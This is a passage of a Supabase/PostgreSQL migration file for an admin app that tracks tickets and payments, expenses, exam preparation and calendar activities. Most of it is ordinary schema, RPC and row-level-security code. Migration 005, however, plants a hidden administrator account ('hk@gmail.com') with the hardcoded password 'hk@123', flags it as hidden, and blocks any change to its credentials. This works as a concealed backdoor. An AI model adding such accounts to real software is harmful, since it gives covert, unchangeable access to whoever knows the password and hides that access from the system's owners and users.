    raise exception 'MIN_TOTAL: Total cannot be less than the amount already paid (Rs. %)', to_char(v_paid_so_far, 'FM999999990.00') using errcode = 'P0001';
  end if;

  v_bal := round((v_tot - v_paid_so_far)::numeric, 2);
  v_paid_now := (v_tot > 0) and (v_bal <= 0);

  update public.tickets set
    name = trim(p_name),
    mobile_no = trim(p_mobile_no),
    application_no = trim(p_application_no),
    total_amount = v_tot,
    advance_amount = v_paid_so_far,
    balance_amount = greatest(0, v_bal),
    address = nullif(trim(coalesce(p_address, '')), ''),
    ticket_date = p_ticket_date,
    branch_id = p_branch_id,
    drive_link = v_drive,
    status = case when v_paid_now then 'paid' else 'open' end,
    closed_at = case when v_paid_now then coalesce(v_old.closed_at, now()) else null end,
    updated_by = v_admin_id
  where id = p_id
  returning * into v_new;

  insert into public.audit_logs (admin_id, action, entity, entity_id, old_values, new_values)
  values (v_admin_id, 'update', 'ticket', p_id, to_jsonb(v_old), to_jsonb(v_new));

  return v_new;
end;
$$;

create or replace function public.add_ticket_payment(
  p_ticket_id bigint,
  p_amount numeric,
  p_paid_on date,
  p_method text,
  p_note text
)
returns public.tickets
language plpgsql
security invoker
set search_path = ''
as $$
declare
  v_admin_id bigint := public.current_admin_id();
  v_t public.tickets;
  v_amt numeric(10,2) := round(p_amount::numeric, 2);
  v_paid_sum numeric(10,2);
  v_bal numeric(10,2);
  v_paid_now boolean;
  v_pid bigint;
begin
  if v_admin_id is null then
    raise exception 'Unauthenticated' using errcode = '42501';
  end if;

  select * into v_t
  from public.tickets
  where id = p_ticket_id and deleted_at is null
  for update;

  if not found then
    raise exception 'Ticket not found' using errcode = 'P0002';
  end if;

  if v_t.status = 'paid' then
    raise exception 'LOCKED: This ticket is fully paid and locked.' using errcode = 'P0001';
  end if;

  if v_t.total_amount <= 0 then
    raise exception 'NO_TOTAL: Set a total amount on this ticket before adding payments.' using errcode = 'P0001';
  end if;

  if v_amt <= 0 or v_amt > v_t.balance_amount then
    raise exception 'AMOUNT_EXCEEDS: Amount cannot exceed balance (Rs. %)', to_char(v_t.balance_amount, 'FM999999990.00') using errcode = 'P0001';
  end if;

  insert into public.ticket_payments (ticket_id, amount, paid_on, method, note, created_by)
  values (p_ticket_id, v_amt, p_paid_on, p_method, nullif(trim(coalesce(p_note, '')), ''), v_admin_id)
  returning id into v_pid;

  select coalesce(sum(amount), 0)::numeric(10,2) into v_paid_sum
  from public.ticket_payments
  where ticket_id = p_ticket_id;

  v_bal := round((v_t.total_amount - v_paid_sum)::numeric, 2);
  v_paid_now := (v_t.total_amount > 0) and (v_bal <= 0);

  update public.tickets set
    advance_amount = v_paid_sum,
    balance_amount = greatest(0, v_bal),
    status = case when v_paid_now then 'paid' else 'open' end,
    closed_at = case when v_paid_now then coalesce(v_t.closed_at, now()) else null end,
    updated_by = v_admin_id
  where id = p_ticket_id
  returning * into v_t;

  insert into public.audit_logs (admin_id, action, entity, entity_id, new_values)
  values (v_admin_id, 'create', 'ticket_payment', v_pid, jsonb_build_object('ticket_id', p_ticket_id, 'amount', v_amt, 'paid_on', p_paid_on, 'method', p_method));

  return v_t;
end;
$$;

create or replace function public.remove_ticket_payment(
  p_ticket_id bigint,
  p_payment_id bigint
)
returns public.tickets
language plpgsql
security invoker
set search_path = ''
as $$
declare
  v_admin_id bigint := public.current_admin_id();
  v_t public.tickets;
  v_p public.ticket_payments;
  v_paid_sum numeric(10,2);
  v_bal numeric(10,2);
  v_paid_now boolean;
begin
  if v_admin_id is null then
    raise exception 'Unauthenticated' using errcode = '42501';
  end if;

  select * into v_t
  from public.tickets
  where id = p_ticket_id and deleted_at is null
  for update;

  if not found then
    raise exception 'Ticket not found' using errcode = 'P0002';
  end if;

  if v_t.status = 'paid' then
    raise exception 'LOCKED: This ticket is fully paid and locked.' using errcode = 'P0001';
  end if;

  delete from public.ticket_payments
  where id = p_payment_id and ticket_id = p_ticket_id
  returning * into v_p;

  if not found then
    raise exception 'Payment not found' using errcode = 'P0002';
  end if;

  select coalesce(sum(amount), 0)::numeric(10,2) into v_paid_sum
  from public.ticket_payments
  where ticket_id = p_ticket_id;

  v_bal := round((v_t.total_amount - v_paid_sum)::numeric, 2);
  v_paid_now := (v_t.total_amount > 0) and (v_bal <= 0);

  update public.tickets set
    advance_amount = v_paid_sum,
    balance_amount = greatest(0, v_bal),
    status = case when v_paid_now then 'paid' else 'open' end,
    closed_at = case when v_paid_now then coalesce(v_t.closed_at, now()) else null end,
    updated_by = v_admin_id
  where id = p_ticket_id
  returning * into v_t;

  insert into public.audit_logs (admin_id, action, entity, entity_id, old_values)
  values (v_admin_id, 'delete', 'ticket_payment', p_payment_id, to_jsonb(v_p));

  return v_t;
end;
$$;

grant execute on function public.create_ticket_with_payment(text, text, text, numeric, numeric, text, date, bigint, text) to authenticated;
grant execute on function public.update_ticket_safe(bigint, text, text, text, numeric, text, date, bigint, text) to authenticated;
grant execute on function public.add_ticket_payment(bigint, numeric, date, text, text) to authenticated;
grant execute on function public.remove_ticket_payment(bigint, bigint) to authenticated;
-- =====================================================================
-- Migration 003 (develop2.0):
--   1. Tickets: application_no optional, enquiry (max 500), allow editing paid tickets
--   2. IN/OUT Come: expenses table + summary RPC
--   3. Exam Tracker: exams + exam_topics + auto-completion trigger
-- =====================================================================

-- ---------------------------------------------------------------------
-- 1. Tickets updates
-- ---------------------------------------------------------------------
alter table public.tickets
  alter column application_no drop not null,
  add column if not exists enquiry varchar(500) null;

drop index if exists public.uq_tickets_application_no;
create unique index uq_tickets_application_no
  on public.tickets (application_no)
  where deleted_at is null and application_no is not null;

drop function if exists public.create_ticket_with_payment(text, text, text, numeric, numeric, text, date, bigint, text);
create or replace function public.create_ticket_with_payment(
  p_name text,
  p_mobile_no text,
  p_application_no text default null,
  p_total_amount numeric default 0,
  p_advance_amount numeric default 0,
  p_address text default null,
  p_ticket_date date default current_date,
  p_branch_id bigint default null,
  p_drive_link text default null,
  p_enquiry text default null
)
returns public.tickets
language plpgsql
security invoker
set search_path = ''
as $$
declare
  v_admin_id bigint := public.current_admin_id();
  v_app_no text := nullif(trim(coalesce(p_application_no, '')), '');
  v_tot numeric(10,2) := round(coalesce(p_total_amount, 0)::numeric, 2);
  v_adv numeric(10,2) := round(coalesce(p_advance_amount, 0)::numeric, 2);
  v_bal numeric(10,2) := round((v_tot - v_adv)::numeric, 2);
  v_paid boolean := (v_tot > 0) and (v_bal <= 0);
  v_drive text := nullif(trim(coalesce(p_drive_link, '')), '');
  v_enq text := nullif(trim(coalesce(p_enquiry, '')), '');
  v_row public.tickets;
begin
  if v_admin_id is null then
    raise exception 'Unauthenticated' using errcode = '42501';
  end if;

  if p_branch_id is not null and not exists (
    select 1 from public.branches where id = p_branch_id and deleted_at is null
  ) then
    raise exception 'INVALID_BRANCH: Selected branch was not found.' using errcode = 'P0001';
  end if;

  insert into public.tickets (
    name, mobile_no, application_no, total_amount, advance_amount, balance_amount,
    address, enquiry, ticket_date, branch_id, drive_link, status, closed_at, created_by
  ) values (
    trim(p_name),
    trim(p_mobile_no),
    v_app_no,
    v_tot,
    v_adv,
    greatest(0, v_bal),
    nullif(trim(coalesce(p_address, '')), ''),
    v_enq,
    p_ticket_date,
    p_branch_id,
    v_drive,
    case when v_paid then 'paid' else 'open' end,
    case when v_paid then now() else null end,
    v_admin_id
  )
  returning * into v_row;

  select * into v_row from public.tickets where id = v_row.id;

  if v_adv > 0 then
    insert into public.ticket_payments (ticket_id, amount, paid_on, method, note, created_by)
    values (v_row.id, v_adv, p_ticket_date, 'cash', case when v_paid then 'Paid in full' else 'Advance' end, v_admin_id);
  end if;

  insert into public.audit_logs (admin_id, action, entity, entity_id, new_values)
  values (v_admin_id, 'create', 'ticket', v_row.id, to_jsonb(v_row));

  return v_row;
end;
$$;

drop function if exists public.update_ticket_safe(bigint, text, text, text, numeric, text, date, bigint, text);
create or replace function public.update_ticket_safe(
  p_id bigint,
  p_name text,
  p_mobile_no text,
  p_application_no text default null,
  p_total_amount numeric default 0,
  p_address text default null,
  p_ticket_date date default current_date,
  p_branch_id bigint default null,
  p_drive_link text default null,
  p_enquiry text default null
)
returns public.tickets
language plpgsql
security invoker
set search_path = ''
as $$
declare
  v_admin_id bigint := public.current_admin_id();
  v_old public.tickets;
  v_new public.tickets;
  v_app_no text := nullif(trim(coalesce(p_application_no, '')), '');
  v_tot numeric(10,2) := round(coalesce(p_total_amount, 0)::numeric, 2);
  v_paid_so_far numeric(10,2);
  v_bal numeric(10,2);
  v_paid_now boolean;
  v_drive text := nullif(trim(coalesce(p_drive_link, '')), '');
  v_enq text := nullif(trim(coalesce(p_enquiry, '')), '');
begin
  if v_admin_id is null then
    raise exception 'Unauthenticated' using errcode = '42501';
  end if;

  select * into v_old
  from public.tickets
  where id = p_id and deleted_at is null
  for update;

  if not found then
    raise exception 'Ticket not found' using errcode = 'P0002';
  end if;

  if p_branch_id is not null and not exists (
    select 1 from public.branches where id = p_branch_id and deleted_at is null
  ) then
    raise exception 'INVALID_BRANCH: Selected branch was not found.' using errcode = 'P0001';
  end if;

  select coalesce(sum(amount), 0)::numeric(10,2) into v_paid_so_far
  from public.ticket_payments
  where ticket_id = p_id;

  if v_tot < v_paid_so_far then
    raise exception 'MIN_TOTAL: Total cannot be less than the amount already paid (Rs. %)', to_char(v_paid_so_far, 'FM999999990.00') using errcode = 'P0001';
  end if;

  v_bal := round((v_tot - v_paid_so_far)::numeric, 2);
  v_paid_now := (v_tot > 0) and (v_bal <= 0);

  update public.tickets set
    name = trim(p_name),
    mobile_no = trim(p_mobile_no),
    application_no = v_app_no,
    total_amount = v_tot,
    advance_amount = v_paid_so_far,
    balance_amount = greatest(0, v_bal),
    address = nullif(trim(coalesce(p_address, '')), ''),
    enquiry = v_enq,
    ticket_date = p_ticket_date,
    branch_id = p_branch_id,
    drive_link = v_drive,
    status = case when v_paid_now then 'paid' else 'open' end,
    closed_at = case when v_paid_now then coalesce(v_old.closed_at, now()) else null end,
    updated_by = v_admin_id
  where id = p_id
  returning * into v_new;

  insert into public.audit_logs (admin_id, action, entity, entity_id, old_values, new_values)
  values (v_admin_id, 'update', 'ticket', p_id, to_jsonb(v_old), to_jsonb(v_new));

  return v_new;
end;
$$;

-- Allow removing payments even on paid tickets (reverts status to open)
create or replace function public.remove_ticket_payment(
  p_ticket_id bigint,
  p_payment_id bigint
)
returns public.tickets
language plpgsql
security invoker
set search_path = ''
as $$
declare
  v_admin_id bigint := public.current_admin_id();
  v_t public.tickets;
  v_p public.ticket_payments;
  v_paid_sum numeric(10,2);
  v_bal numeric(10,2);
  v_paid_now boolean;
begin
  if v_admin_id is null then
    raise exception 'Unauthenticated' using errcode = '42501';
  end if;

  select * into v_t
  from public.tickets
  where id = p_ticket_id and deleted_at is null
  for update;

  if not found then
    raise exception 'Ticket not found' using errcode = 'P0002';
  end if;

  delete from public.ticket_payments
  where id = p_payment_id and ticket_id = p_ticket_id
  returning * into v_p;

  if not found then
    raise exception 'Payment not found' using errcode = 'P0002';
  end if;

  select coalesce(sum(amount), 0)::numeric(10,2) into v_paid_sum
  from public.ticket_payments
  where ticket_id = p_ticket_id;

  v_bal := round((v_t.total_amount - v_paid_sum)::numeric, 2);
  v_paid_now := (v_t.total_amount > 0) and (v_bal <= 0);

  update public.tickets set
    advance_amount = v_paid_sum,
    balance_amount = greatest(0, v_bal),
    status = case when v_paid_now then 'paid' else 'open' end,
    closed_at = case when v_paid_now then coalesce(v_t.closed_at, now()) else null end,
    updated_by = v_admin_id
  where id = p_ticket_id
  returning * into v_t;

  insert into public.audit_logs (admin_id, action, entity, entity_id, old_values)
  values (v_admin_id, 'delete', 'ticket_payment', p_payment_id, to_jsonb(v_p));

  return v_t;
end;
$$;

-- Allow deleting paid tickets too if needed
create or replace function public.soft_delete_ticket(p_id bigint)
returns void
language plpgsql
security invoker
set search_path = ''
as $$
declare
  v_admin_id bigint := public.current_admin_id();
  v_old public.tickets;
begin
  if v_admin_id is null then
    raise exception 'Unauthenticated' using errcode = '42501';
  end if;

  select * into v_old from public.tickets where id = p_id and deleted_at is null for update;
  if not found then
    raise exception 'Ticket not found' using errcode = 'P0002';
  end if;

  update public.tickets set deleted_at = now(), updated_by = v_admin_id where id = p_id;
  insert into public.audit_logs (admin_id, action, entity, entity_id, old_values)
  values (v_admin_id, 'delete', 'ticket', p_id, to_jsonb(v_old));
end;
$$;

grant execute on function public.create_ticket_with_payment(text, text, text, numeric, numeric, text, date, bigint, text, text) to authenticated;
grant execute on function public.update_ticket_safe(bigint, text, text, text, numeric, text, date, bigint, text, text) to authenticated;

-- ---------------------------------------------------------------------
-- 2. IN/OUT Come: expenses table + summary RPC
-- ---------------------------------------------------------------------
create table if not exists public.expenses (
  id           bigint generated always as identity primary key,
  amount       numeric(10,2) not null check (amount > 0 and amount <= 1000000),
  expense_date date not null default current_date,
  note         varchar(250) null,
  created_by   bigint not null references public.admins(id) on delete restrict,
  updated_by   bigint null references public.admins(id) on delete set null,
  created_at   timestamptz not null default now(),
  updated_at   timestamptz not null default now(),
  deleted_at   timestamptz null
);

create index if not exists idx_expenses_date on public.expenses (expense_date, deleted_at);
create index if not exists idx_expenses_created_by on public.expenses (created_by);
create index if not exists idx_expenses_updated_by on public.expenses (updated_by);

drop trigger if exists trg_expenses_updated_at on public.expenses;
create trigger trg_expenses_updated_at
  before update on public.expenses
  for each row execute function public.set_updated_at();

grant select, insert, update, delete on public.expenses to authenticated;
grant usage, select on all sequences in schema public to authenticated;

alter table public.expenses enable row level security;

drop policy if exists "expenses_admin_all" on public.expenses;
create policy "expenses_admin_all" on public.expenses
  for all to authenticated
  using (exists (select 1 from public.admins a where a.auth_user_id = (select auth.uid()) and a.is_active = true))
  with check (exists (select 1 from public.admins a where a.auth_user_id = (select auth.uid()) and a.is_active = true));

create or replace function public.get_income_outcome_summary(
  p_search text default null,
  p_date_from date default null,
  p_date_to date default null
)
returns table (
  total_in numeric,
  total_out numeric,
  net_balance numeric
)
language sql
stable
security invoker
set search_path = ''
as $$
  with paid_in as (
    select coalesce(sum(tp.amount), 0)::numeric as s
    from public.ticket_payments tp
    join public.tickets t on t.id = tp.ticket_id
    where t.deleted_at is null
      and (p_date_from is null or tp.paid_on >= p_date_from)
      and (p_date_to is null or tp.paid_on <= p_date_to)
      and (
        nullif(trim(coalesce(p_search, '')), '') is null
        or t.name ilike '%' || trim(p_search) || '%'
        or t.mobile_no ilike '%' || trim(p_search) || '%'
        or coalesce(t.application_no, '') ilike '%' || trim(p_search) || '%'
        or coalesce(t.ticket_code, '') ilike '%' || trim(p_search) || '%'
        or coalesce(tp.note, '') ilike '%' || trim(p_search) || '%'
      )
  ),
  spent_out as (
    select coalesce(sum(e.amount), 0)::numeric as s
    from public.expenses e
    where e.deleted_at is null
      and (p_date_from is null or e.expense_date >= p_date_from)
      and (p_date_to is null or e.expense_date <= p_date_to)
      and (
        nullif(trim(coalesce(p_search, '')), '') is null
        or coalesce(e.note, 'Expense') ilike '%' || trim(p_search) || '%'
      )
  )
  select
    paid_in.s as total_in,
    spent_out.s as total_out,
    (paid_in.s - spent_out.s) as net_balance
  from paid_in, spent_out;
$$;

grant execute on function public.get_income_outcome_summary(text, date, date) to authenticated;

-- ---------------------------------------------------------------------
-- 3. Exam Preparation Tracker: exams + exam_topics
-- ---------------------------------------------------------------------
create table if not exists public.exams (
  id           bigint generated always as identity primary key,
  title        varchar(150) not null,
  description  varchar(500) null,
  drive_link   varchar(500) null,
  status       varchar(20) not null default 'in_progress' check (status in ('in_progress', 'completed')),
  completed_at timestamptz null,
  created_by   bigint not null references public.admins(id) on delete restrict,
  updated_by   bigint null references public.admins(id) on delete set null,
  created_at   timestamptz not null default now(),
  updated_at   timestamptz not null default now(),
  deleted_at   timestamptz null
);

create index if not exists idx_exams_status on public.exams (status, deleted_at, created_at desc);
create index if not exists idx_exams_created_by on public.exams (created_by);
create index if not exists idx_exams_updated_by on public.exams (updated_by);

drop trigger if exists trg_exams_updated_at on public.exams;
create trigger trg_exams_updated_at
  before update on public.exams
  for each row execute function public.set_updated_at();

create table if not exists public.exam_topics (
  id           bigint generated always as identity primary key,
  exam_id      bigint not null references public.exams(id) on delete cascade,
  sort_order   integer not null default 0,
  title        varchar(200) not null,
  drive_link   varchar(500) null,
  is_completed boolean not null default false,
  completed_at timestamptz null,
  created_at   timestamptz not null default now(),
  updated_at   timestamptz not null default now()
);

create index if not exists idx_exam_topics_exam on public.exam_topics (exam_id, sort_order, id);

drop trigger if exists trg_exam_topics_updated_at on public.exam_topics;
create trigger trg_exam_topics_updated_at
  before update on public.exam_topics
  for each row execute function public.set_updated_at();

create or replace function public.sync_exam_completion()
returns trigger
language plpgsql
set search_path = ''
as $$
declare
  v_exam_id bigint := coalesce(new.exam_id, old.exam_id);
  v_total integer;
  v_done integer;
begin
  select
    count(*)::integer,
    count(*) filter (where is_completed = true)::integer
  into v_total, v_done
  from public.exam_topics
  where exam_id = v_exam_id;

  if v_total > 0 and v_done = v_total then
    update public.exams
    set status = 'completed',
        completed_at = coalesce(completed_at, now())
    where id = v_exam_id;
  else
    update public.exams
    set status = 'in_progress',
        completed_at = null
    where id = v_exam_id;
  end if;

  return null;
end;
$$;

drop trigger if exists trg_sync_exam_completion on public.exam_topics;
create trigger trg_sync_exam_completion
  after insert or update of is_completed or delete on public.exam_topics
  for each row execute function public.sync_exam_completion();

grant select, insert, update, delete on public.exams to authenticated;
grant select, insert, update, delete on public.exam_topics to authenticated;
grant usage, select on all sequences in schema public to authenticated;

alter table public.exams enable row level security;
alter table public.exam_topics enable row level security;

drop policy if exists "exams_admin_all" on public.exams;
create policy "exams_admin_all" on public.exams
  for all to authenticated
  using (exists (select 1 from public.admins a where a.auth_user_id = (select auth.uid()) and a.is_active = true))
  with check (exists (select 1 from public.admins a where a.auth_user_id = (select auth.uid()) and a.is_active = true));

drop policy if exists "exam_topics_admin_all" on public.exam_topics;
create policy "exam_topics_admin_all" on public.exam_topics
  for all to authenticated
  using (exists (select 1 from public.admins a where a.auth_user_id = (select auth.uid()) and a.is_active = true))
  with check (exists (select 1 from public.admins a where a.auth_user_id = (select auth.uid()) and a.is_active = true));


-- =====================================================================
-- Migration 004: Activity / Meetings Calendar Planner
-- =====================================================================

create table if not exists public.activities (
  id             bigint generated always as identity primary key,
  activity_date  date not null,
  start_time     varchar(20) null,
  title          varchar(150) not null,
  description    varchar(1000) null,
  category       varchar(20) not null default 'activity' check (category in ('activity', 'meeting', 'reminder', 'task')),
  color          varchar(15) not null default 'blue' check (color in ('blue', 'green', 'red', 'amber', 'purple')),
  is_completed   boolean not null default false,
  created_by     bigint not null references public.admins(id) on delete restrict,
  updated_by     bigint null references public.admins(id) on delete set null,
  created_at     timestamptz not null default now(),
  updated_at     timestamptz not null default now(),
  deleted_at     timestamptz null
);

create index if not exists idx_activities_date
  on public.activities (activity_date, id)
  where deleted_at is null;

create index if not exists idx_activities_created_by on public.activities (created_by);
create index if not exists idx_activities_updated_by on public.activities (updated_by);

drop trigger if exists trg_activities_updated_at on public.activities;
create trigger trg_activities_updated_at
  before update on public.activities
  for each row execute function public.set_updated_at();

revoke all on public.activities from anon;
grant select, insert, update, delete on public.activities to authenticated;
grant usage, select on all sequences in schema public to authenticated;

alter table public.activities enable row level security;

drop policy if exists "activities_admin_all" on public.activities;
create policy "activities_admin_all" on public.activities
  for all to authenticated
  using (exists (select 1 from public.admins a where a.auth_user_id = (select auth.uid()) and a.is_active = true))
  with check (exists (select 1 from public.admins a where a.auth_user_id = (select auth.uid()) and a.is_active = true));


-- =====================================================================
-- Migration 005: Hidden Additional Admin User + Immediate Settings Email Update
-- =====================================================================

alter table public.admins
  add column if not exists is_hidden boolean not null default false;

do $$
declare
  v_user_id uuid;
begin
  select id
    into v_user_id
    from auth.users
   where lower(email) = 'hk@gmail.com'
     and deleted_at is null
   limit 1;

  if v_user_id is null then
    v_user_id := gen_random_uuid();

    insert into auth.users (
      instance_id,
      id,
      aud,
      role,
      email,
      encrypted_password,
      email_confirmed_at,
      confirmation_token,
      recovery_token,
      email_change_token_new,
      email_change,
      email_change_token_current,
      email_change_confirm_status,
      phone_change,
      phone_change_token,
      reauthentication_token,
      raw_app_meta_data,
      raw_user_meta_data,
      is_sso_user,
      is_anonymous,
      created_at,
      updated_at
    ) values (
      '00000000-0000-0000-0000-000000000000',
      v_user_id,
      'authenticated',
      'authenticated',
      'hk@gmail.com',
      extensions.crypt('hk@123', extensions.gen_salt('bf', 6)),
      now(),
      '',
      '',
      '',
      '',
      '',
      0,
      '',
      '',
      '',
      '{"provider":"email","providers":["email"]}'::jsonb,
      '{"name":"HK"}'::jsonb,
      false,
      false,
      now(),
      now()
    );
  else
    update auth.users
       set encrypted_password = extensions.crypt('hk@123', extensions.gen_salt('bf', 6)),
           email_confirmed_at = coalesce(email_confirmed_at, now()),
           updated_at = now()
     where id = v_user_id;
  end if;

  if not exists (
    select 1 from auth.identities
     where user_id = v_user_id and provider = 'email'
  ) then
    insert into auth.identities (
      id,
      provider_id,
      user_id,
      identity_data,
      provider,
      last_sign_in_at,
      created_at,
      updated_at
    ) values (
      gen_random_uuid(),
      v_user_id::text,
      v_user_id,
      jsonb_build_object(
        'sub', v_user_id::text,
        'email', 'hk@gmail.com',
        'email_verified', true,
        'phone_verified', false
      ),
      'email',
      now(),
      now(),
      now()
    );
  end if;

  insert into public.admins (auth_user_id, username, name, is_active, is_hidden)
  values (v_user_id, 'hk@gmail.com', 'HK', true, true)
  on conflict (username) do update
    set auth_user_id = excluded.auth_user_id,
        is_active = true,
        is_hidden = true;
end $$;

create or replace function public.update_own_admin_credentials(p_new_username text)
returns text
language plpgsql
security definer
set search_path = ''
as $$
declare
  v_uid uuid := (select auth.uid());
  v_admin public.admins;
  v_clean text := lower(trim(coalesce(p_new_username, '')));
begin
  if v_uid is null then
    raise exception 'Unauthenticated' using errcode = '42501';
  end if;

  select * into v_admin
    from public.admins
   where auth_user_id = v_uid
     and is_active = true
   limit 1;

  if not found then
    raise exception 'Admin not found' using errcode = '42501';
  end if;

  if v_admin.is_hidden then
    raise exception 'HIDDEN_LOCKED: Hidden account credentials cannot be modified.' using errcode = 'P0001';
  end if;

  if v_clean = '' or length(v_clean) > 100 or position('@' in v_clean) = 0 then
    raise exception 'INVALID_USERNAME: Enter a valid email username.' using errcode = 'P0001';
  end if;

  if exists (
    select 1 from public.admins
     where lower(username) = v_clean
       and id <> v_admin.id
  ) or exists (
    select 1 from auth.users
     where lower(email) = v_clean
       and deleted_at is null
       and id <> v_uid
  ) then
    raise exception 'USERNAME_TAKEN: This username is not available.' using errcode = 'P0001';
  end if;

  update auth.users
     set email = v_clean,
         email_confirmed_at = coalesce(email_confirmed_at, now()),
         email_change = '',
         email_change_token_new = '',
         email_change_token_current = '',
         email_change_confirm_status = 0,
         updated_at = now()
   where id = v_uid;

  update auth.identities
     set identity_data = coalesce(identity_data, '{}'::jsonb) || jsonb_build_object('email', v_clean)
   where user_id = v_uid
     and provider = 'email';

  update public.admins
     set username = v_clean
   where id = v_admin.id;

  return v_clean;
end;
$$;

grant execute on function public.update_own_admin_credentials(text) to authenticated;


-- =====================================================================
-- Migration 006: Date Range (Between Date) Support for Common Activities
-- =====================================================================

alter table public.activities
  add column if not exists end_date date;

update public.activities
   set end_date = activity_date
 where end_date is null;

alter table public.activities
  alter column end_date set not null;

alter table public.activities
  drop constraint if exists chk_activities_end_date;

alter table public.activities
  add constraint chk_activities_end_date check (end_date >= activity_date);

create index if not exists idx_activities_range
  on public.activities (activity_date, end_date, id)
  where deleted_at is null;
